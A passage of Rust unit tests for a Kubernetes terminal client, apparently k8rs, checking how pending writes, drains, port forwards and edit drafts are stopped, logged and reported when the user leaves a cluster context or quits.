        let (halt, halted) = watch::channel(Halt::Go);
        running(&session, Step::Send, async { None });
        session.op_tasks.borrow_mut()[0].halt = Some(halt);
        begin_op(&app, &session, restart_web(2, Step::Stop));
        assert_eq!(*halted.borrow(), Halt::Go, "the stop of another dialog");
        begin_op(&app, &session, restart_web(1, Step::Stop));
        assert_eq!(*halted.borrow(), Halt::Stop);
        assert_eq!(session.op_tasks.borrow().len(), 1, "no step of its own");
        leave_ops(&mut app, &session, Duration::from_millis(50));
        assert_eq!(*halted.borrow(), Halt::Quit);
    }

    #[test]
    fn leaving_the_context_stops_its_drain_unless_the_user_did() {
        for (before, wanted) in [(Halt::Go, Halt::Left), (Halt::Stop, Halt::Stop)] {
            let session = session();
            let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
            let (halt, halted) = watch::channel(before);
            running(&session, Step::Send, std::future::pending());
            {
                let task = &mut session.op_tasks.borrow_mut()[0];
                task.halt = Some(halt);
                task.asked.0 = Op::Drain {
                    node: "n1".into(),
                    uid: "u".into(),
                };
            }
            leave_context(&mut app, &session, "dev");
            assert_eq!(*halted.borrow(), wanted);
        }
    }

    fn ops_that_go_on() -> [Op; 9] {
        let restart = restart_web(1, Step::Send).op;
        let target = || restart.workload().unwrap().clone();
        let edited = || Edited(serde_json::json!({}).into());
        let undo = Op::RolloutUndo {
            target: target(),
            pod: None,
            to: None,
        };
        let scale = Op::Scale {
            target: target(),
            from: 2,
            to: 3,
            disks_go: false,
        };
        let edit = Op::Replace {
            target: target(),
            from: edited(),
            object: edited(),
        };
        let delete = Op::DeletePod {
            namespace: "lab".into(),
            name: "web-1".into(),
            uid: "u".into(),
            gone: false,
        };
        let cordon = Op::Cordon {
            node: "n1".into(),
            uid: "u".into(),
            cordon: true,
        };
        let approve = Op::ApproveCsr {
            name: "csr-1".into(),
            uid: "u".into(),
            approval: None,
        };
        let suspend = Op::Suspend {
            namespace: "lab".into(),
            name: "tick".into(),
            uid: "u".into(),
            suspend: true,
            told: None,
        };
        let run = Op::RunNow {
            namespace: "lab".into(),
            name: "tick".into(),
            uid: "u".into(),
            run: None,
        };
        [
            restart.clone(),
            undo,
            scale,
            edit,
            delete,
            cordon,
            suspend,
            run,
            approve,
        ]
    }

    // Each write with the halt it gets when its context is left, and whether its success is said.
    fn every_op() -> Vec<(Op, Halt, bool)> {
        let drain = Op::Drain {
            node: "n1".into(),
            uid: "u".into(),
        };
        let evict = Op::Evict {
            node: "n1".into(),
            pod: PodRef {
                namespace: "lab".into(),
                name: "web-1".into(),
                uid: "u".into(),
            },
        };
        let others = [
            (drain, Halt::Left, true),
            (evict, Halt::Left, true),
            (shell_op(), Halt::Go, false),
            (forward_to(8080), Halt::Go, false),
        ];
        let go_on = ops_that_go_on().map(|op| (op, Halt::Go, true));
        go_on.into_iter().chain(others).collect()
    }

    #[test]
    fn leaving_the_context_does_to_each_write_what_was_decided_for_it() {
        for (op, wanted, is_said) in every_op() {
            let session = session();
            let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
            app.confirm_ids = 1;
            let (halt, halted) = watch::channel(Halt::Go);
            running(&session, Step::Send, std::future::pending());
            {
                let task = &mut session.op_tasks.borrow_mut()[0];
                task.halt = Some(halt);
                task.asked.0 = op.clone();
            }
            leave_context(&mut app, &session, "other");
            assert_eq!(*halted.borrow(), wanted, "{op:?}");
            assert!(!session.op_tasks.borrow()[0].handle.is_finished(), "{op:?}");
            apply_msg(
                &mut app,
                &session,
                Msg::Op(1, Box::new(answer(true, "Done."))),
            );
            assert_eq!(app.status.is_some(), is_said, "{op:?}");
        }
    }

    #[test]
    fn a_drain_that_was_left_says_how_far_it_came() {
        let op = Op::Drain {
            node: "n1".into(),
            uid: "u".into(),
        };
        let answer = OpAnswer::Drained(evict::Drained {
            node: "n1".into(),
            end: evict::End::Stopped,
            evicted: 1,
            total: 2,
            removed: 0,
            left: vec![],
            of_daemonsets: 0,
            of_the_node: 0,
            unlogged: Some("The audit log has no line for this result: disk full".into()),
        });
        let text = unseen(&answer, &op).unwrap_or_default();
        let says = "the drain of n1: Stopped by you after 1 of 2 pods.";
        assert!(text.starts_with(says), "{text}");
        assert!(text.ends_with("for this result: disk full"), "{text}");
    }

    #[test]
    fn a_drain_whose_context_was_left_does_not_hold_up_the_next_write() {
        let mut session = session();
        let (tx, rx) = mpsc::channel();
        session.tx = tx;
        let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
        app.confirm_ids = 1;
        let (_goes_on, over) = oneshot::channel::<()>();
        running(&session, Step::Send, std::future::pending());
        {
            let task = &mut session.op_tasks.borrow_mut()[0];
            task.over = Some(over);
            task.asked.0 = Op::Drain {
                node: "n1".into(),
                uid: "u".into(),
            };
        }
        leave_context(&mut app, &session, "other");
        give_ops(&mut app);
        begin_op(&app, &session, restart_web(2, Step::Check));
        let checked = |msg: &Msg| matches!(msg, Msg::Op(2, answer) if matches!(**answer, OpAnswer::Checked(_)));
        let end = Instant::now() + Duration::from_secs(3);
        let answered = std::iter::from_fn(|| {
            rx.recv_timeout(end.saturating_duration_since(Instant::now()))
                .ok()
        })
        .any(|msg| checked(&msg));
        assert!(answered, "the dry-run waits for the drain that was left");
    }

    #[test]
    fn a_refused_write_without_its_line_is_said_on_leaving() {
        let op = restart_web(1, Step::Refuse).op;
        assert_eq!(unseen(&OpAnswer::Refused(Ok(())), &op), None);
        let lost = unseen(&OpAnswer::Refused(Err("disk full".into())), &op);
        let says = "the restart of lab/web: Not sent: writes are off in this context now. \
            The audit log has no line for this: disk full";
        assert_eq!(lost.as_deref(), Some(says));

        let session = session();
        running(&session, Step::Refuse, std::future::pending());
        let told = finish_op(&session, Duration::from_millis(50));
        let says = "the audit log may have no line for the refused restart of lab/web";
        assert_eq!(told.as_deref(), Some(says));
    }

    // A forward that ends as it is told to, and gives `lost` on leaving.
    fn forwarding(session: &Session, id: u64, lost: Option<&'static str>) {
        let (stop, mut stopped) = watch::channel(None);
        let tx = session.tx.clone();
        let handle = session.runtime.spawn(async move {
            let end = stopped.wait_for(Option::is_some).await.map(|end| *end);
            let text = format!("{:?}", end.ok().flatten());
            let _ = tx.send(Msg::ForwardOver(id, Mark::Ok, text));
            lost.map(str::to_owned)
        });
        lock(&session.forwards).push(ForwardTask {
            id,
            context: "dev".into(),
            stop,
            handle,
        });
    }

    #[test]
    fn a_context_switch_a_stop_and_leaving_end_the_forwards() {
        let mut session = session();
        let (tx, rx) = mpsc::channel();
        session.tx = tx;
        let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
        let ended = |app: &mut App| {
            let msg = rx.recv_timeout(Duration::from_secs(5)).unwrap();
            let Msg::ForwardOver(id, _, how) = &msg else {
                panic!("no end");
            };
            let ended = (*id, how.clone());
            apply_msg(app, &session, msg);
            ended
        };
        forwarding(&session, 1, None);
        forwarding(&session, 2, None);
        app.forward_ends = vec![(2, ForwardEnd::Stopped), (2, ForwardEnd::PodGone)];
        start_requests(&mut app, &session);
        assert!(app.forward_ends.is_empty());
        assert_eq!(ended(&mut app), (2, "Some(Stopped)".into()));
        assert_eq!(lock(&session.forwards).len(), 1);
        leave_context(&mut app, &session, "other");
        assert_eq!(ended(&mut app), (1, "Some(ContextLeft)".into()));
        assert!(lock(&session.forwards).is_empty());

        forwarding(&session, 3, None);
        forwarding(&session, 4, Some("disk full"));
        let told = leave_ops(&mut app, &session, Duration::from_secs(5));
        assert_eq!(told.as_deref(), Some("disk full"));
        let mut both = [ended(&mut app), ended(&mut app)];
        both.sort();
        assert_eq!(both.map(|e| e.1), ["Some(Quit)", "Some(Quit)"]);
    }

    fn forward_to(local: u16) -> Op {
        Op::PortForward {
            namespace: "lab".into(),
            pod: "web-1".into(),
            uid: "u".into(),
            remote: 80,
            local,
        }
    }

    // The event loop may be busy with a shell or an editor: the port does not wait for it.
    #[test]
    fn a_forward_that_was_asked_for_before_the_context_was_left_does_not_stay_open() {
        let (tx, rx) = mpsc::channel();
        let session = Session { tx, ..session() };
        *session.target.borrow_mut() = "dev".into();
        let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
        let (url, _typed) = pod(FakePod::Slow);
        let log = scratch("forward-left");
        let audit = || audit::AuditLog::new(Some(log.clone()));
        let next = || rx.recv_timeout(Duration::from_secs(5));
        let step = Step::Send;
        let (old, new) = (free_port(), free_port());

        give_ops_at(&mut app, &session.runtime, &url, audit());
        app.confirm_ids = 1;
        let (id, op) = (1, forward_to(old));
        begin_op(&app, &session, OpRequest { id, op, step });
        apply_msg(&mut app, &session, Msg::LoginGone(0));
        let again = app.switch_request.take().unwrap();
        leave_context(&mut app, &session, &again);
        let opened = next().unwrap();
        assert!(matches!(opened, Msg::Op(1, _)));
        apply_msg(&mut app, &session, opened);
        let over = next().expect("the port stays open and nothing on the screen can stop it");
        assert!(matches!(over, Msg::ForwardOver(1, Mark::Ok, _)));
        assert!(comes_free(old));
        apply_msg(&mut app, &session, over);
        let end = "The forward to lab/web-1 is closed: the context was left.";
        assert_eq!(outcomes(&log), ["sending", end]);
        assert!(lock(&session.forwards).is_empty());
        assert!(app.status.is_none(), "a switch closes it without a word");

        give_ops_at(&mut app, &session.runtime, &url, audit());
        app.confirm_ids = 2;
        let (id, op) = (2, forward_to(new));
        begin_op(&app, &session, OpRequest { id, op, step });
        assert!(matches!(next(), Ok(Msg::Op(2, _))));
        let early = rx.recv_timeout(Duration::from_millis(200));
        assert!(early.is_err(), "one of the new connection is ended too");
        assert!(std::net::TcpStream::connect(("127.0.0.1", new)).is_ok());
        leave_ops(&mut app, &session, Duration::from_secs(5));
        let quit = "The forward to lab/web-1 is closed: k8rs ended.";
        assert_eq!(outcomes(&log), ["sending", end, "sending", quit]);
        clean(&log);
    }

    // In a process where no other test starts a program: see `comes_free`.
    fn assert_passes_alone(test: &str) {
        let ran = std::process::Command::new(std::env::current_exe().unwrap())
            .args(["--exact", test, "--nocapture"])
            .env(ALONE, "1")
            .output()
            .unwrap();
        let said = [ran.stdout, ran.stderr].concat();
        let said = String::from_utf8_lossy(&said);
        assert!(ran.status.success(), "{said}");
        assert!(said.contains("1 passed"), "{said}");
    }

    const ALONE: &str = "K8RS_TEST_ALONE";

    // Whether the port is free the moment the step of a forward that was left is over. The step and
    // this look are one task on the only thread, so the forward cannot close it in between.
    fn is_free_after_its_step(app: &App, runtime: &Runtime, local: u16) -> bool {
        let ops = write_ops(app).unwrap();
        let step = runtime.spawn(async move {
            let (tx, _rx) = mpsc::channel();
            let (_halt, halted) = watch::channel(Halt::Go);
            let (forwards, left) = (ForwardTasks::default(), AtomicU64::new(1));
            let to = (&forwards, &left, &tx);
            let refused = begin_forward(&ops, &forward_to(local), (1, &halted), to).await;
            assert!(refused.is_none(), "it did not open");
            is_free(local)
        });
        runtime.block_on(step).unwrap()
    }

    // It waits for the step of the old one, whose port must be free by then.
    #[test]
    fn the_port_of_a_forward_that_was_left_can_be_asked_for_again_at_once() {
        if std::env::var_os(ALONE).is_none() {
            let test = "tests::the_port_of_a_forward_that_was_left_can_be_asked_for_again_at_once";
            return assert_passes_alone(test);
        }
        let (tx, rx) = mpsc::channel();
        // With one thread the new step runs before the task of the old forward.
        let mut one = tokio::runtime::Builder::new_multi_thread();
        let runtime = one.worker_threads(1).enable_all().build().unwrap();
        let session = Session {
            tx,
            runtime,
            ..session()
        };
        let (url, _typed) = pod(FakePod::Slow);
        let log = scratch("forward-again");
        let local = free_port();
        let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
        let audit = || audit::AuditLog::new(Some(log.clone()));
        give_ops_at(&mut app, &session.runtime, &url, audit());
        let free = is_free_after_its_step(&app, &session.runtime, local);
        assert!(free, "the step is over before the port is closed");
        for id in 1..=5 {
            give_ops_at(&mut app, &session.runtime, &url, audit());
            app.confirm_ids = id;
            let (op, step) = (forward_to(local), Step::Send);
            begin_op(&app, &session, OpRequest { id, op, step });
            if id < 5 {
                leave_context(&mut app, &session, "dev");
            }
        }
        let mut opened = 0;
        while opened < 5 {
            if let Msg::Op(id, answer) = rx.recv_timeout(Duration::from_secs(5)).unwrap() {
                let OpAnswer::Sent(Ok(outcome)) = *answer else {
                    panic!("no answer");
                };
                assert!(outcome.ok, "{id}: {}", outcome.message);
                opened += 1;
            }
        }
        leave_ops(&mut app, &session, Duration::from_secs(5));
        clean(&log);
    }

    #[test]
    fn leaving_cancels_a_forward_that_is_still_opening() {
        let session = session();
        let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
        // It takes connections and never answers.
        let silent = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let url = format!("http://{}", silent.local_addr().unwrap());
        let local = free_port();
        let dir = std::env::temp_dir().join(format!("k8rs-opening-{}", std::process::id()));
        let path = dir.join("audit.log");
        give_ops_at(
            &mut app,
            &session.runtime,
            &url,
            crate::audit::AuditLog::new(Some(path.clone())),
        );
        let (op, step) = (forward_to(local), Step::Send);
        begin_op(&app, &session, OpRequest { id: 1, op, step });
        // The server was asked, so it is opening.
        let _asked = silent.accept().unwrap();
        let told = leave_ops(&mut app, &session, Duration::from_secs(1));
        let text = std::fs::read_to_string(&path).unwrap();
        std::fs::remove_file(&path).unwrap();
        std::fs::remove_dir(&dir).unwrap();
        assert_eq!(told, None);
        let ends = |line: &str| line.rsplit('\t').next().unwrap().to_owned();
        let lines: Vec<String> = text.lines().map(ends).collect();
        assert_eq!(lines, ["sending", "cancelled"]);
        assert!(comes_free(local));
    }

    #[test]
    fn the_end_of_a_forward_names_the_context_only_when_it_was_left() {
        let says = "The forward to lab/web-1 is closed: the context was left. No line.";
        for (left, place) in [(0, ""), (1, "In dev: ")] {
            let session = session();
            forwarding(&session, 1, Some(says));
            session.left_dialog.store(left, Ordering::SeqCst);
            let told = finish_forwards(&session, Duration::from_secs(5));
            assert_eq!(told, Some(format!("{place}{says}")));
        }
    }

    #[test]
    fn leaving_does_not_wait_for_ever_for_the_line_of_a_forward() {
        let session = session();
        let (stop, _) = watch::channel(None);
        let handle = session.runtime.spawn(std::future::pending());
        lock(&session.forwards).push(ForwardTask {
            id: 1,
            context: "dev".into(),
            stop,
            handle,
        });
        let told = finish_forwards(&session, Duration::from_millis(50));
        assert_eq!(told.as_deref(), Some(NO_FORWARD_LINE));
    }

    #[test]
    fn leaving_waits_for_the_answer_but_not_for_ever_and_says_what_is_not_known() {
        let session = session();
        let limit = Duration::from_millis(50);
        assert_eq!(finish_op(&session, limit), None);
        running(&session, Step::Send, async {
            tokio::time::sleep(Duration::from_millis(5)).await;
            Some("the restart of lab/web: Done.".into())
        });
        let done = finish_op(&session, limit);
        assert_eq!(done.as_deref(), Some("the restart of lab/web: Done."));
        running(&session, Step::Send, std::future::pending());
        let text = finish_op(&session, limit).unwrap();
        assert!(
            text.starts_with("no answer yet about the restart of lab/web."),
            "{text}"
        );
        running(&session, Step::Check, std::future::pending());
        assert_eq!(finish_op(&session, limit), None);
    }

    #[test]
    fn a_scale_is_told_by_its_own_name_and_number_on_leaving() {
        let OpRequest { op, .. } = restart_web(1, Step::Send);
        let target = op.workload().unwrap().clone();
        let (from, to) = (2, 3);
        let disks_go = false;
        let scale = Op::Scale {
            target,
            from,
            to,
            disks_go,
        };
        let message = "Done.".into();
        let done = OpAnswer::Sent(Ok(ops::Outcome {
            ok: true,
            template: None,
            message,
        }));
        let says = "the scaling to 3 of lab/web: Done.";
        assert_eq!(unseen(&done, &scale).as_deref(), Some(says));
        let says = "the restart of lab/web: Done.";
        assert_eq!(unseen(&done, &op).as_deref(), Some(says));
    }

    fn start_of_edit() -> EditStart {
        EditStart {
            target: restart_web(1, Step::Send).op.workload().unwrap().clone(),
            from: Edited(serde_json::json!({}).into()),
        }
    }

    fn draft() -> (Draft, std::path::PathBuf) {
        let draft = edit_file(&serde_json::json!({ "kind": "Deployment" })).unwrap();
        let dir = draft.path().parent().unwrap().to_owned();
        (draft, dir)
    }

    #[test]
    fn the_file_of_an_edit_goes_when_it_is_not_wanted_or_the_context_is_left() {
        let (session, mut app) = (session(), with_writes_on(Marks::of(&[])));
        let (late, dir) = draft();
        app.edit_wait = Some(2);
        on_draft(&mut app, &session, 1, Ok((start_of_edit(), late)));
        assert!(!dir.exists() && session.draft.borrow().is_none());

        let (wanted, dir) = draft();
        on_draft(&mut app, &session, 2, Ok((start_of_edit(), wanted)));
        assert!(dir.exists() && session.draft.borrow().is_some());
        leave_context(&mut app, &session, "other");
        assert!(!dir.exists() && session.draft.borrow().is_none());

        give_ops(&mut app);
        app.edit_wait = Some(3);
        on_draft(
            &mut app,
            &session,
            3,
            Err("lab/web no longer exists.".into()),
        );
        assert_eq!(app.status.unwrap().text, "lab/web no longer exists.");
    }

    // The terminal is given back by then, so a second Ctrl+C kills k8rs while it waits.
    #[test]
    fn the_files_of_an_edit_are_gone_before_leaving_waits_for_the_answer() {
        let (session, mut app) = (session(), with_writes_on(Marks::of(&[])));
        give_ops(&mut app);
        let (sent, shown_dir) = draft();
        let object = Ok(Some(serde_json::json!({ "spec": { "replicas": 3 } })));
        let ended = edit::Ended {
            draft: Some(sent),
            object,
        };
        edit_over(&mut app, start_of_edit(), true, Some(ended));
        app.confirm.as_mut().unwrap().stage = app::Stage::Sending;
        let (read, read_dir) = draft();
        *session.draft.borrow_mut() = Some((2, start_of_edit(), read));
        assert!(shown_dir.exists() && read_dir.exists());

        running(&session, Step::Send, async move {
            tokio::time::sleep(Duration::from_millis(100)).await;
            Some(format!("{} {}", shown_dir.exists(), read_dir.exists()))
        });
        let left = leave_ops(&mut app, &session, Duration::from_secs(5));
        assert_eq!(left.as_deref(), Some("false false"), "still on the disk");
    }

    #[test]
    fn a_key_that_comes_with_the_object_still_stops_the_editor() {
        let (session, mut app) = (session(), with_writes_on(Marks::of(&[])));
        give_ops(&mut app);
        for key in [None, Some('?')] {
            let (wanted, dir) = draft();
            app.edit_wait = Some(1);
            on_draft(&mut app, &session, 1, Ok((start_of_edit(), wanted)));
            if let Some(key) = key {
                let key = KeyEvent::new(KeyCode::Char(key), KeyModifiers::NONE);
                apply_key(&mut app, &session, key);
            }
            let opens = take_draft(&mut app, &session).is_some();
            assert_eq!(opens, key.is_none());
            assert!(!dir.exists() && app.edit_wait.is_none());
        }
    }

    #[test]
    fn an_object_is_not_read_for_the_editor_through_the_connection_that_was_left() {
        let (session, mut app) = (session(), with_writes_on(Marks::of(&[])));
        let target = restart_web(1, Step::Send).op.workload().unwrap().clone();
        app.edit_request = Some(EditRequest { id: 1, target });
        drop_requests_until_connected(&mut app, &session);
        assert!(app.edit_request.is_some());
        session.connected.set(false);
        drop_requests_until_connected(&mut app, &session);
        assert!(app.edit_request.is_none());
    }

    #[test]
    fn a_number_is_not_read_through_the_connection_that_was_left() {
        let (session, mut app) = (session(), with_writes_on(Marks::of(&[])));
        let target = restart_web(1, Step::Send).op.workload().unwrap().clone();
        app.scale_request = Some(ScaleRequest { id: 1, target });
        session.connected.set(true);
        drop_requests_until_connected(&mut app, &session);
        assert!(app.scale_request.is_some());
        session.connected.set(false);
        drop_requests_until_connected(&mut app, &session);
        assert!(app.scale_request.is_none());
    }

    #[test]
    fn an_answer_is_told_on_leaving_only_when_no_frame_has_shown_it() {
        let session = session();
        let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
        let sent = || {
            let message = "Done.".into();
            OpAnswer::Sent(Ok(ops::Outcome {
                ok: true,
                template: None,
                message,
            }))
        };
        running(&session, Step::Send, async { Some("told".into()) });
        apply_msg(&mut app, &session, Msg::Op(1, Box::new(sent())));
        let told = finish_op(&session, Duration::from_millis(50));
        assert_eq!(told.as_deref(), Some("told"), "nothing was drawn since");

        running(&session, Step::Send, async { Some("told".into()) });
        apply_msg(&mut app, &session, Msg::Op(7, Box::new(sent())));
        forget_shown_op(&session);
        assert!(!session.op_tasks.borrow().is_empty(), "of another dialog");
        apply_msg(&mut app, &session, Msg::Op(1, Box::new(sent())));
        forget_shown_op(&session);
        assert_eq!(finish_op(&session, Duration::from_millis(50)), None);
    }

    fn answer(ok: bool, message: &str) -> OpAnswer {
        OpAnswer::Sent(Ok(ops::Outcome {
            ok,
            template: None,
            message: message.into(),
        }))
    }

    // A restart of dialog 1 that is on its way, with its dialog open.
    fn restarting() -> (Session, App) {
        let session = session();
        let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
        app.confirm_ids = 1;
        give_ops(&mut app);
        begin_op(&app, &session, restart_web(1, Step::Send));
        (session, app)
    }

    fn told(app: &App) -> Option<(Option<Mark>, &str)> {
        app.status.as_ref().map(|s| (s.mark, s.text.as_str()))
    }

    #[test]
    fn the_answer_of_a_write_whose_context_was_left_is_said() {
        let no_line = "The audit log has no line for this result: disk full";
        let not_logged = "In dev: the restart of lab/web was not sent: \
            the audit log cannot be written: disk full";
        let cases = [
            (
                answer(false, "Not allowed: your user needs patch on deployments."),
                Mark::Error,
                "In dev: the restart of lab/web: Not allowed: your user needs patch on deployments.",
            ),
            (
                answer(true, &format!("Done.\n{no_line}")),
                Mark::Warn,
                "In dev: the restart of lab/web: Done. \
                 The audit log has no line for this result: disk full",
            ),
            (
                answer(true, "Done."),
                Mark::Ok,
                "In dev: the restart of lab/web: Done.",
            ),
            (
                OpAnswer::Sent(Err("disk full".into())),
                Mark::Error,
                not_logged,
            ),
        ];
        for (answer, mark, says) in cases {
            let (session, mut app) = restarting();
            leave_context(&mut app, &session, "other");
            apply_msg(&mut app, &session, Msg::Op(1, Box::new(answer)));
            assert_eq!(told(&app), Some((Some(mark), says)));
        }
    }

    fn drained(end: evict::End, unlogged: Option<&str>) -> OpAnswer {
        OpAnswer::Drained(evict::Drained {
            node: "n1".into(),
            end,
            evicted: 1,
            total: 1,
            removed: 0,
            left: vec![],
            of_daemonsets: 0,
            of_the_node: 0,
            unlogged: unlogged.map(str::to_owned),
        })
    }

    #[test]
    fn what_a_left_context_says_of_an_answer_depends_on_the_write() {
        let drain = Op::Drain {
            node: "n1".into(),
            uid: "u".into(),
        };
        let done = "the drain of n1: n1 is drained: 1 pod evicted.";
        let unlogged = format!("{done} No line.");
        let all = |end, unlogged| late_answer(&drained(end, unlogged), &drain);
        assert_eq!(all(evict::End::Done, None), Some((Mark::Ok, done.into())));
        let warned = all(evict::End::Done, Some("No line."));
        assert_eq!(warned, Some((Mark::Warn, unlogged)));
        let refused = evict::End::Refused(None, "no".into());
        let mark = all(refused, Some("No line.")).map(|(mark, _)| mark);
        assert_eq!(mark, Some(Mark::Error), "worse than a missing line");

        let restart = restart_web(1, Step::Send).op;
        let off = late_answer(&OpAnswer::Refused(Err("disk full".into())), &restart);
        let says = "the restart of lab/web: Not sent: writes are off in this context now. \
            The audit log has no line for this: disk full";
        assert_eq!(off, Some((Mark::Error, says.into())));

        let forward = forward_to(8080);
        assert_eq!(late_answer(&answer(true, "Done."), &forward), None);
        let refused = late_answer(&answer(false, "Not done."), &forward);
        let says = "the forward of lab/web-1: Not done.";
        assert_eq!(refused, Some((Mark::Error, says.into())));
        let refused = late_answer(&answer(false, "Not allowed."), &shell_op());
        let says = "the shell of lab/web-1: Not allowed.";
        assert_eq!(refused, Some((Mark::Error, says.into())));
    }

    #[test]
    fn a_cancel_without_a_line_is_said_once_after_its_context_was_left() {
        let (session, mut app) = (session(), with_writes_on(Marks::of(&[])));
        app.confirm_ids = 1;
        running(&session, Step::Cancel, async { None });
        leave_context(&mut app, &session, "other");
        let lost = OpAnswer::Cancelled(Err("disk full".into()));
        apply_msg(&mut app, &session, Msg::Op(1, Box::new(lost)));
        let says = "In dev: the audit log has no line for the cancel: disk full";
        assert_eq!(told(&app), Some((Some(Mark::Warn), says)));
    }

    #[test]
    fn a_cancel_without_a_line_that_no_frame_has_shown_is_said_after_the_switch() {
        let (session, mut app) = (session(), with_writes_on(Marks::of(&[])));
        app.confirm_ids = 1;
        running(&session, Step::Cancel, async { None });
        let lost = OpAnswer::Cancelled(Err("disk full".into()));
        apply_msg(&mut app, &session, Msg::Op(1, Box::new(lost)));
        leave_context(&mut app, &session, "other");
        let says = "In dev: the audit log has no line for the cancel: disk full";
        assert_eq!(told(&app), Some((Some(Mark::Warn), says)));
    }

    #[test]
    fn a_long_context_name_leaves_room_for_the_answer_and_brings_no_control_character() {
        let (session, mut app) = restarting();
        session.op_tasks.borrow_mut()[0].asked.1 =
            format!("{}\u{1b}[31m/prod", "b".repeat(200)).into();
        leave_context(&mut app, &session, "other");
        let refused = Msg::Op(1, Box::new(answer(false, "Not done.")));
        apply_msg(&mut app, &session, refused);
        let text = app.status.unwrap().text;
        assert!(!text.contains(char::is_control), "{text:?}");
        assert!(text.starts_with("In …b"), "{text}");
        // Where the names of clusters differ.
        let end = "/prod: the restart of lab/web: Not done.";
        assert!(text.ends_with(end), "{text}");
        assert!(text.chars().count() < 70, "{text}");
    }

    fn of_file(file: &str, name: &str) -> ContextId {
        ContextId {
            file: Some(file.into()),
            name: name.into(),
        }
    }

    #[test]
    fn a_write_and_a_retry_keep_the_file_of_their_context() {
        let (session, mut app) = (session(), with_writes_on(Marks::of(&[])));
        let izmir = of_file("/izmir/config", "admin");
        leave_context(&mut app, &session, &izmir);
        assert_eq!(retry_target(&session), izmir);
        give_ops(&mut app);
        begin_op(&app, &session, restart_web(1, Step::Cancel));
        assert_eq!(session.op_tasks.borrow()[0].asked.1, izmir);
    }

    #[test]
    fn a_late_answer_names_the_file_of_its_context() {
        let (session, mut app) = restarting();
        session.op_tasks.borrow_mut()[0].asked.1 = of_file("/izmir/config", "admin");
        leave_context(&mut app, &session, of_file("/ankara/config", "admin"));
        let refused = Msg::Op(1, Box::new(answer(false, "Not done.")));
        apply_msg(&mut app, &session, refused);
        let says = "In admin · /izmir/config: the restart of lab/web: Not done.";
        assert_eq!(told(&app), Some((Some(Mark::Error), says)));
    }

    #[test]
    fn a_late_answer_tells_both_two_names_of_one_file_and_two_files_of_one_name_apart() {
        let deep = "/srv/clusters/production/izmir.yaml";
        let long = "kubernetes-admin@kubernetes";
        for (file, name, says) in [
            (deep, "prod", "In prod · …ction/izmir.yaml: "),
            (deep, "dev", "In dev · …uction/izmir.yaml: "),
            ("/srv/ankara/config", long, "In …rnetes · …ankara/config: "),
            ("/srv/izmir/config", long, "In …rnetes · …/izmir/config: "),
        ] {
            let (session, mut app) = restarting();
            session.op_tasks.borrow_mut()[0].asked.1 = of_file(file, name);
            leave_context(&mut app, &session, "other");
            let refused = Msg::Op(1, Box::new(answer(false, "Not done.")));
            apply_msg(&mut app, &session, refused);
            let text = app.status.unwrap().text;
            assert_eq!(text, format!("{says}the restart of lab/web: Not done."));
        }
    }

    #[test]
    fn one_name_in_two_files_is_told_apart_on_leaving() {
        let session = session();
        for file in ["/ankara/config", "/izmir/config"] {
            running(&session, Step::Cancel, async { Some("disk full".into()) });
            session.op_tasks.borrow_mut().last_mut().unwrap().asked.1 = of_file(file, "admin");
        }
        session.left_dialog.store(1, Ordering::SeqCst);
        let told = finish_op(&session, Duration::from_secs(5));
        let says = "In admin · /ankara/config: the audit log has no line for the cancel: disk full\n\
            In admin · /izmir/config: the audit log has no line for the cancel: disk full";
        assert_eq!(told.as_deref(), Some(says));
    }

    // It was read in the same batch as the key or the login that left the context.
    #[test]
    fn an_answer_that_no_frame_has_shown_is_said_after_the_context_was_left() {
        let (session, mut app) = restarting();
        let refused = Msg::Op(1, Box::new(answer(false, "Not done.")));
        apply_msg(&mut app, &session, refused);
        let says = "In dev: the restart of lab/web: Not done.";
        // The second one is left before a frame too.
        for name in ["other", "third"] {
            leave_context(&mut app, &session, name);
            assert_eq!(told(&app), Some((Some(Mark::Error), says)), "{name}");
        }
        forget_shown_op(&session);
        leave_context(&mut app, &session, "dev");
        assert_eq!(told(&app), None, "it was on the screen");
    }

    #[test]
    fn a_closed_guard_sends_nothing_and_still_leaves_a_line_of_every_try() {
        let session = session();
        let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
        let path =
            std::env::temp_dir().join(format!("k8rs-guard-{}/audit.log", std::process::id()));
        give_ops_with_log(&mut app, &path);
        app.marks = Marks::of(&["dev"]);
        for step in [Step::Check, Step::Send, Step::Cancel] {
            begin_op(&app, &session, restart_web(1, step));
            assert_eq!(finish_op(&session, Duration::from_secs(5)), None);
        }
        let text = std::fs::read_to_string(&path).unwrap();
        let outcomes: Vec<&str> = text.lines().filter_map(|l| l.rsplit('\t').next()).collect();
        let refused = "refused: writes are off in this context now";
        assert_eq!(outcomes, [refused, refused, "cancelled"]);
        std::fs::remove_file(&path).unwrap();
        std::fs::remove_dir(path.parent().unwrap()).unwrap();
    }

    #[test]
    fn leaving_a_dialog_leaves_a_cancelled_line_whatever_ended_it() {
        type Leave = fn(&mut App, &Session) -> Option<String>;
        let limit = Duration::from_secs(5);
        let quit: Leave = |app, session| leave_ops(app, session, Duration::from_secs(5));
        // `Esc` and the keys of a switch can be handled before the next draw.
        let switch: Leave = |app, session| {
            apply_msg(app, session, key(KeyCode::Esc, KeyModifiers::NONE));
            leave_context(app, session, "other");
            None
        };
        for (name, leave) in [("quit", quit), ("switch", switch)] {
            let session = session();
            let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
            let dir = std::env::temp_dir().join(format!("k8rs-{name}-{}", std::process::id()));
            let path = dir.join("audit.log");
            give_ops_with_log(&mut app, &path);
            let owned = serde_json::json!({"metadata": {"name": "db-0", "namespace": "lab",
                "ownerReferences": [{"apiVersion": "apps/v1", "kind": "StatefulSet", "name": "db",
                    "uid": "u", "controller": true}]}});
            let pod = serde_json::from_value(owned).unwrap();
            apply_pods(&mut app, KindUpdate::Listed(vec![pod]));
            app.tab = crate::app::Tab::Pods;
            let t = key(KeyCode::Char('t'), KeyModifiers::NONE);
